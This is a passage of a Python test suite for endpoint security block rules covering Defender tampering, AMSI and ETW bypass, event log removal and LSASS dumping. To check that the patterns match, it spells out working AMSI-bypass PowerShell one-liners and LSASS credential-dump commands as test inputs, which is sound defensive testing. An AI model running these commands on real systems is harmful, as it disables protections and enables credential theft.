        ("p*w*sh*.exe", r"*mppreference*exclusion*\users\*"),
        ("p*w*sh*.exe", r"*mppreference*exclusion*\temp*"),
        ("schtasks.exe", r"*\temp\*"),
        ("schtasks.exe", "* /create*p*w*sh*-enc*"),
        ("schtasks.exe", "* /create*mshta*"),
        ("schtasks.exe", "*change*windows defender*"),
        ("schtasks.exe", "*disable*windows defender*"),
        ("schtasks.exe", "*delete*windows defender*"),
        ("p*w*sh*.exe", "*disable-scheduledtask*defender*"),
        ("p*w*sh*.exe", "*unregister-scheduledtask*defender*"),
        ("rundll32.exe", "*script:*"),
        ("rundll32.exe", r"*\temp\*"),
        ("*script.exe", r"*\temp\*"),
        ("mshta.exe", r"*\users\*"),
        ("mshta.exe", r"*\temp\*"),
        ("mshta.exe", r"*\programdata\*"),
        ("p*w*sh*.exe", "*amsiinitfailed*"),
        ("p*w*sh*.exe", "*amsiutils*"),
        ("p*w*sh*.exe", "*amsi*virtualprotect*"),
        ("p*w*sh*.exe", "*amsi*writeprocessmemory*"),
        ("p*w*sh*.exe", "*complus_etwenabled=0*"),
        ("p*w*sh*.exe", "*amsi*bypass*"),
        ("net*.exe", "*stop*security*service*"),
        ("sc.exe", "*stop*wdnis*"),
        ("net*.exe", "*stop*wdnis*"),
        ("p*w*sh*.exe", "*stop-service*wdnis*"),
        ("p*w*sh*.exe", "*remove-eventlog*security*"),
        ("p*w*sh*.exe", "*remove-eventlog*system*"),
        ("p*w*sh*.exe", "*remove-eventlog*application*"),
        ("regsvr32.exe", r"*\temp\*"),
    ):
        assert (target, value) in pc_blocks, (target, value)
    # 1.23: 52 startup-demotion command rules were folded into registry Start
    # blocks; they must not reappear as duplicate process_create rules.
    for retired in (
        ("sc.exe", "*config*windefend*start*=*demand*"),
        ("sc.exe", "*config*wscsvc*start*=*demand*"),
        ("sc.exe", "*config*mpssvc*start*=*demand*"),
        ("sc.exe", "*config*sense*start*=*demand*"),
        ("sc.exe", "*config*securityhealthservice*start*=*demand*"),
        ("sc.exe", "*config*appidsvc*start*=*demand*"),
        ("p*w*sh*.exe", "*set-service*defend*manual*"),
        ("p*w*sh*.exe", "*set-service*mpssvc*manual*"),
        ("p*w*sh*.exe", "*set-service*firewall*manual*"),
        ("p*w*sh*.exe", "*set-service*wscsvc*manual*"),
        ("p*w*sh*.exe", "*set-service*sense*manual*"),
        ("p*w*sh*.exe", "*set-service*appidsvc*manual*"),
        ("p*w*sh*.exe", "*set-service*securityhealthservice*manual*"),
    ):
        assert retired not in pc_blocks, retired
    assert not any(t == "sc.exe" and "delete" in v for t, v in pc_blocks)
    # Registry delete_key block covers sc delete/reg delete/PowerShell equally.
    dk_blocks = {
        (r["target"].lower(), r["value"], tuple(r["operations"]))
        for r in rules if r["type"] == "registry" and r["action"] == "block"
        and r["operations"] == ["delete_key"]
    }
    for service in ("windefend", "wdnissvc", "wdfilter", "wdnisdrv", "sense",
                    "mpssvc", "wscsvc", "appidsvc", "eventlog", "bfe",
                    "securityhealthservice", "trustedinstaller"):
        assert (fr"hklm\system\*controlset*\services\{service}", "", ("delete_key",)) in dk_blocks

    for command, pattern in (
        (r"powershell -c $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils');"
         r"$a.GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)",
         "*amsiinitfailed*"),
        (r"powershell -c $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils');"
         r"$a.GetField('amsiContext','NonPublic,Static').SetValue($null,[IntPtr]::Zero)",
         "*amsiutils*"),
        (r"powershell -c $p=[Runtime.InteropServices.Marshal]::GetProcAddress("
         r"$m,'AmsiScanBuffer'); VirtualProtect($p,0x1000,0x40,[ref]$old)",
         "*amsi*virtualprotect*"),
        (r"cmd /c set COMPlus_ETWEnabled=0 && powershell -nop -c whoami",
         "*complus_etwenabled=0*"),
        ("powershell -File amsi-bypass.ps1", "*amsi*bypass*"),
    ):
        assert fnmatch.fnmatchcase(command.lower(), pattern), (command, pattern)
    for command in (
        "powershell -NoProfile -Command Get-Process",
        r"powershell -ExecutionPolicy Bypass -File C:\Tools\amsi_audit.ps1",
        r"powershell -c echo AmsiScanBuffer documentation",
        r"cmd /c set COMPlus_ETWEnabled=1 && echo 0",
    ):
        for pattern in (
            "*amsiinitfailed*", "*amsiutils*",
            "*amsi*virtualprotect*", "*amsi*writeprocessmemory*",
            "*complus_etwenabled=0*", "*amsi*bypass*",
        ):
            assert not fnmatch.fnmatchcase(command.lower(), pattern), (command, pattern)

    # Signed LOLBin / minidumper LSASS dump tools: block only when lsass is named.
    for target, value in (
        ("*minidump*.exe", "*lsass*"),
        ("*createdump*.exe", "*lsass*"),
        ("*sqldumper*.exe", "*lsass*"),
        ("*procdump*.exe", "*lsass*"),
        ("rundll32.exe", "*comsvcs*minidump*"),
        ("rundll32.exe", "*comsvcs*#24*"),
    ):
        assert (target, value) in pc_blocks, (target, value)
    for image, command, target, pattern in (
        (r"C:\Tools\minidumper.exe", r"minidumper.exe -n -t 0x2 lsass_gitmd 1468",
         "*minidump*.exe", "*lsass*"),
        (r"C:\Tools\minidump64.exe", r"minidump64.exe 700 lsass.dmp",
         "*minidump*.exe", "*lsass*"),
        (r"C:\Tools\procdump.exe", r"procdump.exe -ma lsass.exe out.dmp",
         "*procdump*.exe", "*lsass*"),
        (r"C:\Windows\System32\rundll32.exe",
         r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 640 C:\Temp\lsass.dmp full",
         "*rundll32*.exe", "*comsvcs*minidump*"),
    ):
        assert fnmatch.fnmatchcase(image.lower(), target), (image, target)
        assert fnmatch.fnmatchcase(command.lower(), pattern), (command, pattern)
    for image, command, target, pattern in (
        (r"C:\Tools\minidumper.exe", r"minidumper.exe -n -t 0x2 app_crash 1468",
         "*minidump*.exe", "*lsass*"),
        (r"C:\Tools\minidumper.exe", r"minidumper.exe -n -t 0x2 crashdump 1468",
         "*minidump*.exe", "*lsass*"),
        (r"C:\Windows\System32\rundll32.exe", r"rundll32.exe comsvcs.dll, #0",
         "*rundll32*.exe", "*comsvcs*minidump*"),
        (r"C:\Tools\procdump.exe", r"procdump.exe -ma 1468 out.dmp",
         "*procdump*.exe", "*lsass*"),
    ):
        assert not (fnmatch.fnmatchcase(image.lower(), target)
                    and fnmatch.fnmatchcase(command.lower(), pattern)), (image, command)

    # False-positive guards: re-enabling Defender, automatic service repair and
    # Program Files exclusions must not match the new block patterns.
    for command in (
        "powershell -Command Set-MpPreference -DisableRealtimeMonitoring $false",
        "powershell -Command Set-MpPreference -DisableRealtimeMonitoring 0",
        "powershell -Command Set-MpPreference -DisableRealtimeMonitoring False",
    ):
        assert not fnmatch.fnmatchcase(command.lower(), "*set-mppreference*-disable*true*")
        assert not fnmatch.fnmatchcase(command.lower(), "*set-mppreference*-disable*1*")
    assert fnmatch.fnmatchcase(
        "powershell -Command Set-MpPreference -DisableRealtimeMonitoring:1".lower(),
        "*set-mppreference*-disable*1*")
    assert fnmatch.fnmatchcase(
        "powershell -Command Set-MpPreference -DisableRealtimeMonitoring 1".lower(),
        "*set-mppreference*-disable*1*")
    assert not fnmatch.fnmatchcase(
        "powershell -Command Set-Service -Name WinDefend -StartupType Automatic".lower(),
        "*set-service*defend*stop*")
    assert not fnmatch.fnmatchcase(
        "powershell -Command Add-MpPreference -ExclusionPath 'C:\\Program Files\\Corp'".lower(),
        r"*mppreference*exclusion*\users\*")
    assert not fnmatch.fnmatchcase(
        "powershell -Command Add-MpPreference -ExclusionPath 'C:\\Program Files\\Corp'".lower(),
        r"*mppreference*exclusion*\temp*")
    assert fnmatch.fnmatchcase(
        "powershell -Command Add-MpPreference -ExclusionPath 'C:\\Users\\Public\\Corp'".lower(),
        r"*mppreference*exclusion*\users\*")
    assert fnmatch.fnmatchcase(
        "powershell -Command Add-MpPreference -ExclusionPath 'C:\\Windows\\Temp'".lower(),
        r"*mppreference*exclusion*\temp*")

    pc_monitors = {(r["target"].lower(), r["value"].lower())
                   for r in rules if r["type"] == "process_create"
                   and r["action"] == "monitor"}
    pc_blocks = {(r["target"].lower(), r["value"].lower())
                 for r in rules if r["type"] == "process_create"
                 and r["action"] == "block"}
    assert ("netsh.exe", "*advfirewall*state*off*") in pc_blocks
    assert ("netsh.exe", "*advfirewall*reset*") in pc_blocks
    assert ("netsh.exe", "*firewall*opmode*disable*") in pc_blocks
    assert ("netsh.exe", "*advfirewall*reset*") not in pc_monitors
    assert ("netsh.exe", "*firewall*opmode*disable*") not in pc_monitors
    for service in ("windefend", "wscsvc", "mpssvc", "securityhealthservice", "eventlog", "bfe"):
        assert ("sc.exe", f"*sdset*{service}*") in pc_blocks
    image_monitors = {(r["target"].lower(), r["value"]) for r in rules
                      if r["type"] == "kernel_image"}
    assert (r"*\users\*", "kernel") in image_monitors
    assert (r"*\recycle.bin\*", "kernel") in image_monitors
    thread_targets = {r["target"].lower() for r in rules
                      if r["type"] == "thread_create"}
    for target in ("*explorer.exe", "*spoolsv.exe", "*wmiprvse.exe",
                   "*searchindexer.exe", "*sgrmbroker.exe"):
        assert target in thread_targets, target
